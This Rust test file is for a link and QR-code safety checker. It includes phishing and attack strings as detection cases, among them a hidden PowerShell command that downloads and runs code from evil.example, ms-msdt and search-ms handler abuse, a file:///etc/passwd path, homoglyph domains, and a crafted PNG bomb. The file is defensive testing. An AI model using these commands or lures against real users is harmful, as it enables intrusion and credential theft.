use super::*;
use image::{GrayImage,Luma};

fn titles(link:&str) -> Vec<String> {
    check(link).findings.into_iter().map(|f| f.title).collect()
}

#[test]
fn ordinary_links_are_left_alone() {
    for link in [
        "https://www.google.com/search?q=petri",
        "https://github.com/PyMite6941/petri",
        "https://en.wikipedia.org/wiki/Petri_dish",
        "https://www.bbc.co.uk/news",
        "example.com/page",
        "https://login.microsoftonline.com/common/oauth2",
        "https://example.com/app.js",
        "https://pineapple.com",
        "https://example.com/?next=https://example.com/home",
    ] {
        assert_eq!(titles(link),Vec::<String>::new(),"{}",link);
    }
}

#[test]
fn says_who_really_owns_a_link() {
    for (link,site) in [
        ("https://paypal.com.account-check.example.co.uk/login","example.co.uk"),
        ("https://www.google.com@evil.example/","evil.example"),
        // browsers read \ as /, so the site is evil.example here
        ("https://evil.example\\@google.com/","evil.example"),
        ("https://someone.github.io/","someone.github.io"),
    ] {
        assert_eq!(check(link).site.as_deref(),Some(site),"{}",link);
    }
}

#[test]
fn dangerous_links_are_caught() {
    for link in [
        "https://www.google.com@evil.example/",
        "https://xn--80ak6aa92e.com/",             // apple, all in Cyrillic
        "https://pаypal.com/",                      // one Cyrillic letter
        "https://paypa1.com/",
        "https://rnicrosoft.com/",
        "https://secure.g00gle.com/",
        "https://amazón.com/",
        "javascript:alert(1)",
        "java\nscript:alert(1)",
        "data:text/html,<h1>login</h1>",
        "file://attacker.example/share/x",
        "ms-msdt:/id PCWDiagnostic",
        "search-ms:query=x&crumb=location:\\\\evil.example",
        "https://example.com/\u{202e}gpj.exe",
        "https://google.com/url?q=https://paypa1.com",
    ] {
        assert!(check(link).is_dangerous(),"{}: {:?}",link,titles(link));
    }
}

#[test]
fn suspicious_links_get_a_warning() {
    for (link,title) in [
        ("http://example.com","Not encrypted"),
        ("https://bit.ly/abc","A short link hides where it goes"),
        ("https://203.0.113.9/","Uses a number instead of a name"),
        // the same address, written as one number
        ("https://3405803785/","Uses a number instead of a name"),
        ("http://192.168.0.1/","Points inside your own network"),
        ("http://2130706433/","Points inside your own network"),
        ("http://router/","Points inside your own network"),
        ("https://example.com:8443/","Uses an unusual door"),
        ("https://example.com/files/setup%2Eexe","Downloads a program"),
        ("https://paypal.secure-login.example","Mentions paypal, but is not theirs"),
        ("https://paypal-support.com","Mentions paypal, but is not theirs"),
        ("https://microsft.com","Almost spells microsoft"),
        ("https://google.top","May not be the real google"),
        ("https://google.com/url?q=https://example.org/a","May pass you on to example.org"),
        ("tel:+19005550100","Calls a phone number"),
    ] {
        assert!(titles(link).iter().any(|t| t == title),"{}: {:?}",link,titles(link));
    }
    assert!(!titles("https://münchen.de/").is_empty());
    assert!(!check("https://münchen.de/").is_dangerous(),"accents are normal");
    assert!(!check("https://пример.рф/").is_dangerous(),"so are other alphabets");
    assert!(!check("https://google.de").is_dangerous());
}

#[test]
fn only_websites_can_be_opened() {
    for text in ["javascript:alert(1)","file:///etc/passwd","tel:123","hello there","","localhost files"] {
        assert!(check(text).url.is_none(),"{}",text);
    }
    assert_eq!(check("example.com:8443/x").url.unwrap().as_str(),"https://example.com:8443/x");
    assert!(check(&format!("https://example.com/{}","a".repeat(20_000))).url.is_none());
}

#[test]
fn qr_codes_say_what_they_would_do() {
    let title = |text:&str| qr::explain(text).findings[0].title.clone();
    assert_eq!(title("WIFI:T:WPA;S:Cafe;P:secret;;"),"Joins a Wi-Fi network");
    assert_eq!(title("wifi:S:Free;;"),"Joins an unprotected Wi-Fi network");
    assert!(qr::explain(r"WIFI:S:a\;b;T:WPA;;").findings[0].detail.contains("\"a;b\""));
    assert_eq!(title("otpauth://totp/x?secret=ABC"),"A secret for making login codes");
    assert_eq!(title("bitcoin:abc?amount=1"),"Asks for a payment");
    assert_eq!(title("SMSTO:+19005550100:hi"),"Writes a text message");
    assert!(qr::explain("HTTPS://PAYPA1.COM/").is_dangerous());
    assert!(qr::explain("powershell -w hidden -c \"iex (iwr https://evil.example/a)\"").findings.iter().any(|f| f.title.contains("Downloads something")));
}

// "https://example.com" as a real code, so reading one needs no other program
const CODE:&str = include_str!("example-qr.txt");

fn code(invert:bool) -> GrayImage {
    let rows:Vec<&str> = CODE.lines().collect();
    let side = rows.len() as u32 * 8;
    GrayImage::from_fn(side,side,|x,y| {
        let dark = rows[(y / 8) as usize].as_bytes()[(x / 8) as usize] == b'#';
        Luma([if dark != invert { 0 } else { 255 }])
    })
}

#[test]
fn reads_codes_from_pictures() {
    let folder = std::env::temp_dir().join(format!("petri-qr-{}",std::process::id()));
    std::fs::create_dir_all(&folder).unwrap();
    for (name,invert) in [("a.png",false),("b.png",true),("c.jpg",false),("d.bmp",false)] {
        let path = folder.join(name);
        code(invert).save(&path).unwrap();
        let codes = qr::read_file(&path).unwrap_or_else(|e| panic!("{}: {}",name,e));
        assert_eq!(codes.len(),1,"{}",name);
        assert_eq!(codes[0].text,"https://example.com");
        assert!(codes[0].checked.url.is_some());
    }
    let blank = folder.join("blank.png");
    GrayImage::from_pixel(100,100,Luma([255])).save(&blank).unwrap();
    assert!(qr::read_file(&blank).unwrap_err().contains("no QR code"));

    // a small file that claims to be 60000 x 60000
    let mut bomb = std::fs::read(&blank).unwrap();
    bomb[16..24].copy_from_slice(&[0,0,0xea,0x60,0,0,0xea,0x60]);
    std::fs::write(folder.join("bomb.png"),bomb).unwrap();
    assert!(qr::read_file(&folder.join("bomb.png")).is_err());
    std::fs::write(folder.join("text.png"),"hello").unwrap();
    assert!(qr::read_file(&folder.join("text.png")).is_err());
    std::fs::remove_dir_all(&folder).unwrap();
}
